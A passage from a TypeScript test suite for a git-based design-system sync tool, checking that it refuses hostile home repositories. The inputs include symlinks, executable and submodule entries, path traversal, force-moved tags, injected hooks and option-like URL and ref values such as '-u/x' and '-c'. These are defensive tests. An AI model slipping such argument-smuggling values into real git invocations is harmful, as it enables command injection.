      fs.chmodSync(path.join(c.root, leftover), 0o644);
    }
  });

  it("refuses to plan while this user's apply holds the repository's lock in the per-user folder the command was given", async () => {
    const c = consumer();
    const r = await withApplyLock(fs.realpathSync.native(c.root), c.env, () => sync(c));
    expect(r.code).toBe(2);
    expect(r.io.stderr.join('\n')).toMatch(/apply/);
    expect(exists(c.root, '.izzy-ds/plan.json')).toBe(false);
  });
});

describe('homePinStep', () => {
  it('replaces only the home pin in the config text, and is a no-op for the same pin', () => {
    const v1: HomePin = { url: HOME_URL, ref: 'izzy-ds-home@0.1.0', commit: 'a'.repeat(40), digest: `sha256:${'b'.repeat(64)}` }; // test inputs
    const v2: HomePin = { url: HOME_URL, ref: 'izzy-ds-home@0.2.0', commit: 'c'.repeat(40), digest: `sha256:${'d'.repeat(64)}` };
    const configText = consumerConfig(v1);
    const step = homePinStep(configText, v2);
    expect(step).toMatchObject({ kind: 'integrate', path: CONFIG_PATH, before: configText });
    if (step.kind !== 'integrate') throw new Error('not an integrate');
    expect(JSON.parse(step.after)).toEqual({ ...JSON.parse(configText), home: v2 });
    // the text around the home value is kept byte for byte
    expect(step.after.slice(0, step.after.indexOf('"home"'))).toBe(configText.slice(0, configText.indexOf('"home"')));
    const same = homePinStep(configText, v1);
    expect(same.kind === 'integrate' && same.after).toBe(configText);
    // a config written on one line keeps its text when the pin is the same, and stays one valid JSON when it isn't
    const compact = JSON.stringify(JSON.parse(configText));
    const kept = homePinStep(compact, v1);
    expect(kept.kind === 'integrate' && kept.after).toBe(compact);
    const moved = homePinStep(compact, v2);
    expect(moved.kind === 'integrate' && JSON.parse(moved.after)).toEqual({ ...JSON.parse(compact), home: v2 });
  });

  it("refuses a pin Plan 0's config can't hold, such as a SHA-256 commit", () => {
    const v1: HomePin = { url: HOME_URL, ref: 'izzy-ds-home@0.1.0', commit: 'a'.repeat(40), digest: `sha256:${'b'.repeat(64)}` }; // test inputs
    expect(() => homePinStep(consumerConfig(v1), { ...v1, commit: 'c'.repeat(64) })).toThrow(
      expect.objectContaining({ name: 'PlanError', code: 'invalid', message: expect.stringContaining("can't be pinned in .izzy-ds/config.json") }),
    );
  });
});

describe('syncSteps', () => {
  it('deletes a mounted file the artifact no longer lists, and one the home renamed only in letter case unless this disk holds both names as one file', async () => {
    const root = tempDir('izzy-ds-consumer-');
    const pin: HomePin = { url: HOME_URL, ref: TAG('0.1.0'), commit: 'a'.repeat(40), digest: `sha256:${'b'.repeat(64)}` }; // test inputs
    write(root, CONFIG_PATH, consumerConfig(pin));
    write(root, `${HOME_DIR}/specs/Button.md`, SPEC); // the previous sync's name
    write(root, `${HOME_DIR}/specs/old.md`, '# old (test input)\n');
    // the temp volume's own answer: does the lower-case spelling reach the file written as Button.md?
    const caseInsensitive = exists(root, `${HOME_DIR}/specs/button.md`);
    const listed = { 'specs/button.md': sha256(SPEC) };
    const artifact = artifactText(listed);
    const fetched = {
      commit: 'c'.repeat(40),
      digest: sha256(artifact),
      artifact: parseArtifact(artifact),
      files: new Map<string, Uint8Array>([
        ['specs/button.md', SPEC],
        [ARTIFACT_PATH, Buffer.from(artifact)],
      ]),
    };
    const { steps } = await syncSteps(root, fetched, await loadConfig(root), []);
    // on a case-sensitive disk Button.md is a second file the check would flag forever, so it goes
    expect(pathsOf(steps, 'delete')).toEqual(caseInsensitive ? [`${HOME_DIR}/specs/old.md`] : [`${HOME_DIR}/specs/Button.md`, `${HOME_DIR}/specs/old.md`]);
    expect(pathsOf(steps, 'create')).toEqual([`${HOME_DIR}/specs/button.md`, `${HOME_DIR}/${ARTIFACT_PATH}`]);
  });

  it('deletes a leftover whose folded name matches a listed path that is another file on this disk', async () => {
    const root = tempDir('izzy-ds-consumer-');
    const pin: HomePin = { url: HOME_URL, ref: TAG('0.1.0'), commit: 'a'.repeat(40), digest: `sha256:${'b'.repeat(64)}` }; // test inputs
    write(root, CONFIG_PATH, consumerConfig(pin));
    // test input: the listed name in NFC and a leftover in NFD; a disk that keeps both as two files gets the delete
    const nfc = 'specs/café.md';
    const nfd = 'specs/café.md';
    write(root, `${HOME_DIR}/${nfd}`, '# old (test input)\n');
    const sameFile = exists(root, `${HOME_DIR}/${nfc}`);
    const body = Buffer.from('# new (test input)\n');
    const artifact = artifactText({ [nfc]: sha256(body) });
    const fetched = {
      commit: 'c'.repeat(40),
      digest: sha256(artifact),
      artifact: parseArtifact(artifact),
      files: new Map<string, Uint8Array>([
        [nfc, body],
        [ARTIFACT_PATH, Buffer.from(artifact)],
      ]),
    };
    const on = fs.readdirSync(path.join(root, HOME_DIR, 'specs'))[0]!; // the name as this disk lists it
    const { steps } = await syncSteps(root, fetched, await loadConfig(root), []);
    expect(pathsOf(steps, 'delete')).toEqual(sameFile ? [] : [`${HOME_DIR}/specs/${on}`]);
  });

  it("leaves implementation paths under .github/, .izzy-ds/, a CODEOWNERS host or a package manifest out of a consumer's block, with a note each", async () => {
    const root = tempDir('izzy-ds-consumer-');
    const pin: HomePin = { url: HOME_URL, ref: TAG('0.1.0'), commit: 'a'.repeat(40), digest: `sha256:${'b'.repeat(64)}` }; // test inputs
    write(root, CONFIG_PATH, consumerConfig(pin));
    const kept = 'src/components/Button.tsx';
    // test inputs: specs a home release could publish, each giving one consumer path to the design-system owners
    const refused = [
      '.github/workflows/release.yml',
      '.GitHub/CODEOWNERS',
      '.izzy-ds/codeowners',
      'CODEOWNERS',
      'docs/CODEOWNERS',
      'package.json',
      'app/package-lock.json',
      'ios/Podfile.lock',
      'android/gradle/libs.versions.toml',
    ];
    const files = new Map<string, Uint8Array>();
    [kept, ...refused].forEach((at, i) =>
      files.set(`specs/components/c${i}.md`, Buffer.from(SPEC.toString('utf8').replace('name: Button', `name: C${i}`).replace(`web: ${kept}`, `web: ${at}`))),
    );
    const artifact = artifactText(Object.fromEntries([...files].map(([p, b]) => [p, sha256(b)])));
    files.set(ARTIFACT_PATH, Buffer.from(artifact));
    const fetched = { commit: 'c'.repeat(40), digest: sha256(artifact), artifact: parseArtifact(artifact), files };
    const { steps, notes } = await syncSteps(root, fetched, await loadConfig(root), [OWNER]);
    const block = (steps.find((s) => s.kind === 'managed-block') as { block: string }).block.split('\n');
    expect(block).toContain(`/${kept} ${OWNER}`);
    for (const at of refused) {
      expect(block.filter((l) => l.startsWith(`/${at} `))).toEqual([]);
      expect(notes).toContainEqual(expect.stringContaining(JSON.stringify(at)));
    }
  });

  it.skipIf(process.platform === 'win32')('refuses a symlink planted in the mounted home, naming it', async () => {
    const c = consumer();
    await synced(c);
    fs.symlinkSync('../PRODUCT.md', path.join(c.root, HOME_DIR, 'specs/link.md'));
    await refuses(c, `${HOME_DIR}/specs/link.md`, 'symlink');
  }, limit(60_000));
});

describe('parseHomeSpec', () => {
  it('splits <url>#<ref> at the last #', () => {
    expect(parseHomeSpec('https://example.invalid/home.git#izzy-ds-home@0.1.0')).toEqual({ url: 'https://example.invalid/home.git', ref: 'izzy-ds-home@0.1.0' });
    expect(parseHomeSpec('vendor/home#izzy-ds-home@0.1.0')).toEqual({ url: 'vendor/home', ref: 'izzy-ds-home@0.1.0' });
  });

  it.each([
    ['-u/x#v1', 'an option-like URL'],
    ['https://h/x#-c', 'an option-like ref'],
    ['http://h/x#v1', 'plain http'],
    ['file:///x#v1', 'a file URL'],
    ['../home#v1', 'a path out of the repository'],
    ['vendor/../../home#v1', 'a .. segment'],
    ['https://h/x#a..b', 'a .. in the ref'],
    ['https://h/x#a//b', 'a // in the ref'],
    ['https://h/x#v1.lock', 'a ref ending .lock'],
    ['https://h/x#v1+build', "a + the config's ref rule refuses"],
    ['https://h/x', 'no ref'],
    ['https://h/x#', 'an empty ref'],
  ])('refuses %s (%s)', (spec) => {
    expect(() => parseHomeSpec(spec)).toThrow(expect.objectContaining({ name: 'PlanError', code: 'invalid' }));
  });
});

describe('listHomeTags', () => {
  it("lists the izzy-ds-home@* tags without refs/tags/, drops peeled lines and sorts them", async () => {
    const root = tempDir('izzy-ds-consumer-');
    const calls: { args: string[]; cwd: string; protocol?: string }[] = [];
    // test inputs: what ls-remote prints for a home with a lightweight and an annotated tag, and two names the pattern
    // matches by their end (ls-remote prefixes '*/', and '*' matches '/') that are no home version
    const listing = [
      `${'a'.repeat(40)}\trefs/tags/izzy-ds-home@0.2.0`,
      `${'b'.repeat(40)}\trefs/tags/izzy-ds-home@0.1.0`,
      `${'c'.repeat(40)}\trefs/tags/izzy-ds-home@0.2.0^{}`,
      `${'d'.repeat(40)}\trefs/tags/x/refs/tags/izzy-ds-home@9.9.9`,
      `${'e'.repeat(40)}\trefs/tags/izzy-ds-home@1.0/x`,
      '',
    ].join('\n');
    const fake: GitRunner = async (args, opts) => {
      calls.push({ args, cwd: opts.cwd, ...(opts.protocol ? { protocol: opts.protocol } : {}) });
      return { code: 0, stdout: new TextEncoder().encode(listing), stderr: '' };
    };
    expect(await listHomeTags(root, 'https://example.invalid/home.git', fake)).toEqual(['izzy-ds-home@0.1.0', 'izzy-ds-home@0.2.0']);
    // an https home: https alone is allowed, and no git version is asked for
    expect(calls).toEqual([
      { args: [...protocolFlags('https'), 'ls-remote', '--tags', '--', 'https://example.invalid/home.git', 'refs/tags/izzy-ds-home@*'], cwd: root, protocol: 'https' },
    ]);
    expect(protocolFlags('https')).toEqual(['-c', 'protocol.allow=never', '-c', 'protocol.https.allow=always']);
  });

  it('lists the real tags of a local home', async () => {
    const c = consumer();
    expect(await listHomeTags(c.root, HOME_URL)).toEqual([TAG('0.1.0'), TAG('0.2.0'), TAG('0.3.0')]);
  });
});

describe('fetchHomeArtifact', { timeout: limit(60_000) }, () => {
  it('allows each git call only the protocol it needs, puts -- before each URL, never checks out, and removes its scratch repository', async () => {
    const c = consumer();
    const calls: string[][] = [];
    const protocols: (string | undefined)[] = [];
    const recording: GitRunner = (args, opts) => {
      calls.push([...args]);
      protocols.push(opts.protocol);
      return remoteGit(args, opts);
    };
    const v1 = rel('0.1.0');
    const fetched = await fetchHomeArtifact(c.root, { url: HOME_URL, ref: v1.tag }, { expectCommit: v1.commit, git: recording });
    expect(fetched.commit).toBe(v1.commit);
    expect(fetched.digest).toBe(v1.digest);
    expect(fetched.artifact).toEqual(v1.artifact);
    for (const [p, b] of Object.entries(v1.files)) expect(Buffer.from(fetched.files.get(p)!)).toEqual(b);
    expect(sha256(fetched.files.get(ARTIFACT_PATH)!)).toBe(v1.digest);
    expect(await listHomeTags(c.root, HOME_URL, recording)).toContain(v1.tag);

    expect(calls.length).toBeGreaterThan(4);
    calls.forEach((args, i) => {
      const reaches = args.includes('fetch') || args.includes('ls-remote');
      // a local home: the calls that reach it allow `file` alone, every other call no protocol at all
      expect(args.slice(0, reaches ? 4 : 2)).toEqual(protocolFlags(reaches ? 'file' : undefined));
      expect(args.filter((a) => /^protocol\..*\.allow=always$/.test(a))).toEqual(reaches ? ['protocol.file.allow=always'] : []);
      expect(protocols[i]).toBe(reaches ? 'file' : undefined);
      expect(args).not.toContain('checkout');
      expect(args).not.toContain('-C');
    });
    // ls-remote takes the URL after `--`; a fetch names the scratch repository's remote after `--`, its URL a -c value
    const listing = calls.filter((a) => a.includes('ls-remote'));
    expect(listing).toHaveLength(1);
    expect(listing[0]![listing[0]!.indexOf('--') + 1]).toMatch(/vendor[/\\]home$/);
    const fetches = calls.filter((a) => a.includes('fetch'));
    expect(fetches.length).toBeGreaterThanOrEqual(1);
    for (const args of fetches) {
      expect(args[args.indexOf('--') + 1]).toBe('izzy-home');
      expect(args[args.findIndex((a) => a.startsWith('remote.izzy-home.url=')) - 1]).toBe('-c');
      expect(args.find((a) => a.startsWith('remote.izzy-home.url='))).toMatch(/^remote\.izzy-home\.url=.*vendor[/\\]home$/);
    }
    // the tag's commit and trees only (--filter=blob:none), the tree without sizes, and every blob through cat-file --batch
    expect(fetches[0]).toEqual(expect.arrayContaining(['--filter=blob:none', '--depth=1', '--no-tags']));
    expect(calls.find((a) => a.includes('ls-tree'))).not.toContain('-l');
    const catFiles = calls.filter((a) => a.includes('cat-file'));
    expect(catFiles.every((a) => a.includes('--batch') || a.includes('--batch-check'))).toBe(true);
    expect(catFiles.filter((a) => a.includes('--batch'))).toHaveLength(2); // tokens-dist/artifact.json, then every listed file at once
    // a local home is fetched only by a git with upload-pack's lazy-fetch fix: the version is asked first
    expect(calls[0]).toEqual([...protocolFlags(), '--version']);
    const init = calls.find((a) => a.includes('init'))!;
    expect(fs.existsSync(init.at(-1)!)).toBe(false);
    // every call on the scratch repository names it with --git-dir and turns auto-maintenance off
    for (const args of calls.filter((a) => a.some((x) => x.startsWith('--git-dir=')) || a.includes('init'))) {
      for (const kv of ['maintenance.auto=false', 'gc.auto=0']) expect(args[args.indexOf(kv) - 1]).toBe('-c');
      if (!args.includes('init')) expect(args).toContain(`--git-dir=${init.at(-1)!}`);
    }
    for (const args of calls.filter((a) => a.includes('fetch'))) expect(args).toContain('--no-auto-maintenance');
  });

  it('removes its scratch repository when verification fails too', async () => {
    const c = hostileConsumer([{ path: 'specs/button.md', mode: '100644', bytes: SPEC }], { 'specs/button.md': sha256('not the spec (test input)') });
    const calls: string[][] = [];
    const recording: GitRunner = (args, opts) => {
      calls.push([...args]);
      return remoteGit(args, opts);
    };
    await expect(fetchHomeArtifact(c.root, { url: HOME_URL, ref: TAG('0.1.0') }, { git: recording })).rejects.toThrow('specs/button.md');
    const init = calls.find((a) => a.includes('init'))!;
    expect(fs.existsSync(init.at(-1)!)).toBe(false);
  });

  it('fetches into its own scratch repository whatever GIT_DIR the environment names', async () => {
    const c = consumer();
    const decoy = tempDir('izzy-ds-decoy-');
    git(decoy, 'init', '-q', '-b', 'main');
    vi.stubEnv('GIT_DIR', path.join(decoy, '.git'));
    const v1 = rel('0.1.0');
    const fetched = await fetchHomeArtifact(c.root, { url: HOME_URL, ref: v1.tag });
    expect(fetched.commit).toBe(v1.commit);
    expect(fs.existsSync(path.join(decoy, '.git/refs/izzy'))).toBe(false);
    expect(fs.readdirSync(path.join(decoy, '.git/objects/pack'))).toEqual([]);
  });

  it.skipIf(process.platform === 'win32')('runs no hook, whatever hooks or template the global configuration names', async () => {
    const c = consumer();
    const hooks = tempDir('izzy-ds-hooks-'); // test input: a template folder and a hooks folder that record any run
    const marker = path.join(hooks, 'ran');
    for (const name of ['reference-transaction', 'post-checkout', 'post-merge', 'pre-auto-gc']) {
      write(hooks, `hooks/${name}`, `#!/bin/sh\necho ${name} >> '${marker}'\n`);
      fs.chmodSync(path.join(hooks, 'hooks', name), 0o755);
    }
    vi.stubEnv('GIT_CONFIG_COUNT', '4');
    vi.stubEnv('GIT_CONFIG_KEY_2', 'core.hooksPath');
    vi.stubEnv('GIT_CONFIG_VALUE_2', path.join(hooks, 'hooks'));
    vi.stubEnv('GIT_CONFIG_KEY_3', 'init.templateDir');
    vi.stubEnv('GIT_CONFIG_VALUE_3', hooks);
    const v1 = rel('0.1.0');
    expect((await fetchHomeArtifact(c.root, { url: HOME_URL, ref: v1.tag })).commit).toBe(v1.commit);
    expect(fs.existsSync(marker)).toBe(false);
  });

  it('refuses a local home on a git without upload-pack’s lazy-fetch fix, naming the version it needs, before any other git runs', async () => {
    const c = consumer();
    for (const old of ['git version 2.45.0', 'git version 2.39.3 (Apple Git-146)', 'git version 2.44.0.windows.1', 'git version 2.36.6']) {
      const calls: string[][] = [];
      // test input: what an older git prints for --version; every other call would reach the real git
      const older: GitRunner = (args, opts) => {
        calls.push([...args]);
        if (args.includes('--version')) return Promise.resolve({ code: 0, stdout: new TextEncoder().encode(`${old}\n`), stderr: '' });
        return remoteGit(args, opts);
      };
      await expect(fetchHomeArtifact(c.root, { url: HOME_URL, ref: TAG('0.1.0') }, { git: older })).rejects.toThrow(/2\.45\.1/);
      await expect(listHomeTags(c.root, HOME_URL, older)).rejects.toThrow(/2\.45\.1/);
      expect(calls.every((a) => a.includes('--version'))).toBe(true);
    }
    // a backport of the fix passes, and the fetch goes on
    const patched: GitRunner = (args, opts) =>
      args.includes('--version') ? Promise.resolve({ code: 0, stdout: new TextEncoder().encode('git version 2.39.4 (test input)\n'), stderr: '' }) : remoteGit(args, opts);
    expect((await fetchHomeArtifact(c.root, { url: HOME_URL, ref: TAG('0.1.0') }, { git: patched })).commit).toBe(rel('0.1.0').commit);
  });

  it('knows which gits have upload-pack’s lazy-fetch fix (git 2.45.1 and the backports to 2.39-2.44)', () => {
    const fixed = ['2.39.4', '2.39.5', '2.40.2', '2.41.1', '2.42.2', '2.43.4', '2.43.7', '2.44.1', '2.45.1', '2.46.0', '2.56.1', '3.0.0', '2.45.1.windows.1'];
    const unfixed = ['2.36.0', '2.38.9', '2.39.3', '2.40.1', '2.41.0', '2.42.1', '2.43.3', '2.44.0', '2.45.0', '1.9.9', 'not a version'];
    for (const v of fixed) expect(hasLazyFetchFix(v), v).toBe(true);
    for (const v of unfixed) expect(hasLazyFetchFix(v), v).toBe(false);
  });

  it('gives a remote git call the one protocol it needs, never a credential prompt, and the askpass helpers the environment has', () => {
    const base = { PATH: '/usr/bin', GIT_ASKPASS: '/opt/ci/askpass (test input)', SSH_ASKPASS: '/opt/ci/ssh-askpass (test input)', GCM_INTERACTIVE: 'always' };
    for (const [protocol, allowed] of [['file', 'file'], ['https', 'https'], [undefined, '']] as const) {
      const env = remoteGitEnv(base, protocol);
      expect(env.GIT_ALLOW_PROTOCOL).toBe(allowed);
      expect(env.GIT_TERMINAL_PROMPT).toBe('0');
      expect(env.GCM_INTERACTIVE).toBe('never');
      expect(env.GIT_NO_LAZY_FETCH).toBe('1');
      expect(env.GIT_ASKPASS).toBe(base.GIT_ASKPASS);
      expect(env.SSH_ASKPASS).toBe(base.SSH_ASKPASS);
    }
  });

  it('gives a remote git call literal pathspecs, whatever the environment says of them (#262)', () => {
    for (const name of ['GIT_ICASE_PATHSPECS', 'GIT_GLOB_PATHSPECS', 'GIT_NOGLOB_PATHSPECS', 'Git_Glob_Pathspecs', 'GIT_LITERAL_PATHSPECS']) {
      const env = remoteGitEnv({ PATH: '/usr/bin', [name]: name === 'GIT_LITERAL_PATHSPECS' ? '0' : '1' }, undefined);
      expect(Object.entries(env).filter(([key]) => /pathspecs$/i.test(key)), name).toEqual([['GIT_LITERAL_PATHSPECS', '1']]);
    }
  });

  it('fetches with auto-maintenance off on every scratch call even when the configuration leaves it on', async () => {
    const c = consumer();
    vi.stubEnv('GIT_CONFIG_COUNT', '0'); // test input: isolateGit's maintenance.auto=false and gc.auto=0 removed
    const calls: string[][] = [];
    const recording: GitRunner = (args, opts) => {
      calls.push([...args]);
      return remoteGit(args, opts);
    };
    const fetched = await fetchHomeArtifact(c.root, { url: HOME_URL, ref: TAG('0.1.0') }, { git: recording });
    expect(fetched.commit).toBe(rel('0.1.0').commit);
    expect(fetched.warnings ?? []).toEqual([]);
    const scratch = calls.filter((a) => a.includes('init') || a.some((x) => x.startsWith('--git-dir=')));
    expect(scratch.length).toBeGreaterThan(3);
    for (const args of scratch) {
      expect(args).toEqual(expect.arrayContaining(['maintenance.auto=false', 'gc.auto=0']));
      if (args.includes('fetch')) expect(args).toContain('--no-auto-maintenance');
    }
    expect(fs.existsSync(calls.find((a) => a.includes('init'))!.at(-1)!)).toBe(false);
  });

  it('fetches when the global configuration sets safe.bareRepository=explicit', async () => {
    const c = consumer();
    vi.stubEnv('GIT_CONFIG_COUNT', '3');
    vi.stubEnv('GIT_CONFIG_KEY_2', 'safe.bareRepository');
    vi.stubEnv('GIT_CONFIG_VALUE_2', 'explicit'); // test input: the defence against embedded bare repositories
    expect((await fetchHomeArtifact(c.root, { url: HOME_URL, ref: TAG('0.1.0') })).commit).toBe(rel('0.1.0').commit);
  });

  it.skipIf(process.platform === 'win32' || process.getuid?.() === 0)(
    'warns, naming the scratch folder, when it can’t be removed, and never hides the result or the refusal',
    async () => {
      const c = consumer();
      let scratch = '';
      // test input: a folder the scratch repository can't empty (no write permission), made right after `init`
      const locking: GitRunner = async (args, opts) => {
        const r = await remoteGit(args, opts);
        if (args.includes('init')) {
          scratch = args.at(-1)!;
          fs.mkdirSync(path.join(scratch, 'locked'));
          fs.writeFileSync(path.join(scratch, 'locked', 'f'), 'x');
          fs.chmodSync(path.join(scratch, 'locked'), 0o555);
        }
        return r;
      };
      const unlock = () => {
        fs.chmodSync(path.join(scratch, 'locked'), 0o755);
        fs.rmSync(scratch, { recursive: true, force: true });
      };
      try {
        const fetched = await fetchHomeArtifact(c.root, { url: HOME_URL, ref: TAG('0.1.0') }, { git: locking });
        expect(fetched.commit).toBe(rel('0.1.0').commit);
        expect(fetched.warnings).toEqual([expect.stringContaining(scratch)]);
        unlock();
        // the plan carries the warning as a note, beside the steps it would have had anyway
        const plan = await planSync(c.root, { createdAt: PLANNED }, { git: locking, env: c.env });
        expect(plan.notes).toContainEqual(expect.stringContaining(scratch));
        expect(plan.steps.length).toBeGreaterThan(0);
        unlock();
        const moved = await fetchHomeArtifact(c.root, { url: HOME_URL, ref: TAG('0.1.0') }, { expectCommit: 'f'.repeat(40), git: locking }).then(
          () => null,
          (err: unknown) => err as Error,
        );
        expect(moved).toMatchObject({ name: 'PlanError' });
        expect(moved!.message.startsWith(`tag ${TAG('0.1.0')} moved: pinned ${'f'.repeat(40)}, now ${rel('0.1.0').commit}`)).toBe(true);
        expect(moved!.message).toContain(scratch);
      } finally {
        unlock();
      }
    },
  );

  it("reports git's fatal line, not a warning printed before it", async () => {
    const root = tempDir('izzy-ds-consumer-');
    // test input: what a git that warns, then fails, prints
    const failing: GitRunner = async () => ({ code: 128, stdout: new Uint8Array(), stderr: 'warning: filtering not recognized by server, ignoring\nfatal: the real reason (test input)\n' });
    await expect(fetchHomeArtifact(root, { url: 'https://example.invalid/home.git', ref: TAG('0.1.0') }, { git: failing })).rejects.toThrow(
      'failed: fatal: the real reason (test input)',
    );
  });

  it('refuses an http or file URL before running git', async () => {
    const root = tempDir('izzy-ds-consumer-');
    const calls: string[][] = [];
    const recording: GitRunner = async (args) => {
      calls.push(args);
      return { code: 0, stdout: new Uint8Array(), stderr: '' };
    };
    for (const url of ['http://h/x', 'file:///x', '-u/x'])
      await expect(fetchHomeArtifact(root, { url, ref: 'v1' }, { git: recording })).rejects.toMatchObject({ name: 'PlanError', code: 'invalid' });
    await expect(fetchHomeArtifact(root, { url: 'https://h/x', ref: '-c' }, { git: recording })).rejects.toMatchObject({ name: 'PlanError', code: 'invalid' });
    expect(calls).toEqual([]);
  });
});

// ---- hostile homes (Review Focus 4): trees made with hash-object and update-index, so links and modes exist anywhere ----

const SPEC = fs.readFileSync(path.resolve('test/fixtures/specs/components/button.md')); // test input
interface Entry {
  path: string;
  mode: string;
  bytes?: string | Buffer;
  oid?: string;
}
const artifactText = (files: Record<string, string>) =>
  // test input: an artifact shaped as Task 8 writes it, listing `files`
  prettyJson({ version: 1, kit: '0.0.0-test', tools: {}, generators: [], sourceCommit: null, inputsDigest: sha256(prettyJson(files)), files });

// A consumer pinned to a home whose tag points at a tree of exactly `entries` plus tokens-dist/artifact.json listing `listed`.
function hostileConsumer(entries: Entry[], listed: Record<string, string>, artifactMode = '100644'): Consumer {
  const root = tempDir('izzy-ds-consumer-');
  const at = path.join(root, HOME_URL);
  fs.mkdirSync(at, { recursive: true });
  git(at, 'init', '-q', '-b', 'main');
  const blobs = tempDir('izzy-ds-blobs-');
  const artifact = artifactText(listed);
  for (const [i, e] of [{ path: ARTIFACT_PATH, mode: artifactMode, bytes: artifact } as Entry, ...entries].entries()) {
    let oid = e.oid;
    if (oid === undefined) {
      const file = path.join(blobs, String(i));
      fs.writeFileSync(file, e.bytes!);
      oid = git(at, 'hash-object', '-w', '--no-filters', file).trim();
    }
    git(at, '-c', 'core.ignorecase=false', 'update-index', '--add', '--cacheinfo', `${e.mode},${oid},${e.path}`);
  }
  const tree = git(at, 'write-tree').trim();
  const commit = git(at, 'commit-tree', tree, '-m', 'hostile home (test input)').trim();
  git(at, 'tag', TAG('0.1.0'), commit);
  write(root, CONFIG_PATH, consumerConfig({ url: HOME_URL, ref: TAG('0.1.0'), commit, digest: sha256(artifact) }));
  return { root, env: { XDG_CONFIG_HOME: path.join(tempDir('izzy-ds-user-'), 'config') } };
}

// sync refuses with exit 2, every needle in its message, and the consumer tree as it was
async function refuses(c: Consumer, ...needles: string[]): Promise<void> {
  const before = await readTree(c.root);
  const r = await sync(c);
  expect(r.io.stdout).toEqual([]);
  expect(r.code).toBe(2);
  const err = r.io.stderr.join('\n');
  for (const n of needles) expect(err).toContain(n);
  expect(await readTree(c.root)).toEqual(before);
}

describe('hostile homes', { timeout: limit(60_000) }, () => {
  it('refuses a listed symlink', async () => {
    const link = 'button-real.md'; // test input: the link's target
    await refuses(hostileConsumer([{ path: 'specs/button.md', mode: '120000', bytes: link }], { 'specs/button.md': sha256(link) }), 'specs/button.md', 'symlink');
  });

  it('refuses a listed file committed executable (100755)', async () => {
    await refuses(hostileConsumer([{ path: 'specs/button.md', mode: '100755', bytes: SPEC }], { 'specs/button.md': sha256(SPEC) }), 'specs/button.md', 'executable');
  });

  it('refuses a listed path that is a submodule entry (160000)', async () => {
    const gitlink = 'deadbeef'.repeat(5); // test input: a commit the home never holds
    await refuses(hostileConsumer([{ path: 'specs/button.md', mode: '160000', oid: gitlink }], { 'specs/button.md': sha256(SPEC) }), 'specs/button.md', 'submodule');
  });

  it('refuses an artifact listing tokens-dist/x.sh or ../x.json', async () => {
    await refuses(hostileConsumer([{ path: 'tokens-dist/x.sh', mode: '100644', bytes: 'echo x\n' }], { 'tokens-dist/x.sh': sha256('echo x\n') }), 'tokens-dist/x.sh');
    await refuses(hostileConsumer([], { '../x.json': sha256('{}\n') }), '../x.json');
  });

  it('refuses a listed file whose digest is wrong', async () => {
    await refuses(hostileConsumer([{ path: 'specs/button.md', mode: '100644', bytes: SPEC }], { 'specs/button.md': sha256('not the spec (test input)') }), 'specs/button.md', 'digest');
  });

  it('refuses two listed paths a case-insensitive disk would take for one', async () => {
    const lower = Buffer.from('# a (test input)\n');
    const upper = Buffer.from('# A (test input)\n');
    const entries = [
      { path: 'specs/a.md', mode: '100644', bytes: lower },
      { path: 'specs/A.md', mode: '100644', bytes: upper },
    ];
    await refuses(hostileConsumer(entries, { 'specs/a.md': sha256(lower), 'specs/A.md': sha256(upper) }), 'specs/a.md', 'specs/A.md');
  });

  it('refuses a listed file the tree lacks', async () => {
    await refuses(hostileConsumer([], { 'specs/missing.md': sha256(SPEC) }), 'specs/missing.md');
  });

  it('refuses a tokens-dist/artifact.json that is a symlink or executable', async () => {
    await refuses(hostileConsumer([], {}, '120000'), ARTIFACT_PATH, 'symlink');
    await refuses(hostileConsumer([], {}, '100755'), ARTIFACT_PATH, 'executable');
  });

  it('refuses a listed file over 16 MiB', async () => {
    const big = Buffer.alloc(16 * 1024 * 1024 + 1, 0x20); // test input
    await refuses(hostileConsumer([{ path: 'tokens-dist/big.json', mode: '100644', bytes: big }], { 'tokens-dist/big.json': sha256(big) }), 'tokens-dist/big.json', '16 MiB');
  });

  it('refuses a listed file that is not UTF-8 text', async () => {
    const latin1 = Buffer.from([0x23, 0x20, 0xe9, 0x0a]); // test input: '# é' in Latin-1
    const c = hostileConsumer([{ path: 'specs/latin.md', mode: '100644', bytes: latin1 }], { 'specs/latin.md': sha256(latin1) });
    await refuses(c, 'specs/latin.md', 'UTF-8');
    // the fetch itself refuses it, before any plan is made
    await expect(fetchHomeArtifact(c.root, { url: HOME_URL, ref: TAG('0.1.0') })).rejects.toThrow("specs/latin.md isn't UTF-8 text");
  });

  it('refuses a pinned tag that was force-moved to another commit', async () => {
    const c = consumer();
    const home = path.join(c.root, HOME_URL);
    git(home, 'commit', '-q', '--allow-empty', '-m', 'moved (test input)');
    git(home, 'tag', '-f', TAG('0.1.0'));
    const now = git(home, 'rev-parse', 'HEAD').trim();
    await refuses(c, `tag ${TAG('0.1.0')} moved: pinned ${rel('0.1.0').commit}, now ${now}`);
  });

  it("refuses an artifact whose digest isn't the pinned one at the pinned commit", async () => {
    const c = consumer();
    const config = JSON.parse(text(c.root, CONFIG_PATH)) as { home: HomePin };
    write(c.root, CONFIG_PATH, consumerConfig({ ...config.home, digest: rel('0.2.0').digest }));
    await refuses(c, rel('0.1.0').digest, rel('0.2.0').digest);
  });
});

// ---- what a fetch may cost (fix round 1): the caps are parameters, so these use small ones ----

const scratchOf = (args: string[]) => args.find((a) => a.startsWith('--git-dir='))?.slice('--git-dir='.length);
const KIB = 1024;

describe('fetch bounds', { timeout: limit(60_000) }, () => {
  it('has a 32 MiB total cap and a 10,000-file cap by default', () => {
    expect(MAX_HOME_TOTAL_BYTES).toBe(32 * 1024 * 1024);
    expect(MAX_HOME_FILES).toBe(10_000);
  });

  it('refuses when a server that ignores --filter=blob:none fills the scratch folder past the cap, and fetches only the listed blobs from one that honours it', async () => {
    const big = randomBytes(200 * KIB); // test input: incompressible bytes the artifact doesn't list
    const c = hostileConsumer(
      [
        { path: 'specs/button.md', mode: '100644', bytes: SPEC },
        { path: 'assets/big.bin', mode: '100644', bytes: big },
      ],
      { 'specs/button.md': sha256(SPEC) },
    );
    const home = path.join(c.root, HOME_URL);
    // a local home's upload-pack reads only its own config, where uploadpack.allowFilter is off by default
    const ignored = fetchHomeArtifact(c.root, { url: HOME_URL, ref: TAG('0.1.0') }, { maxTotalBytes: 64 * KIB });
    await expect(ignored).rejects.toThrow(/--filter=blob:none/);
    await expect(fetchHomeArtifact(c.root, { url: HOME_URL, ref: TAG('0.1.0') }, { maxTotalBytes: 64 * KIB })).rejects.toThrow(/65536/);

    git(home, 'config', 'uploadpack.allowFilter', 'true'); // test input: the home's own config allows filters
    const calls: { args: string[]; input?: string }[] = [];
    const recording: GitRunner = (args, opts) => {
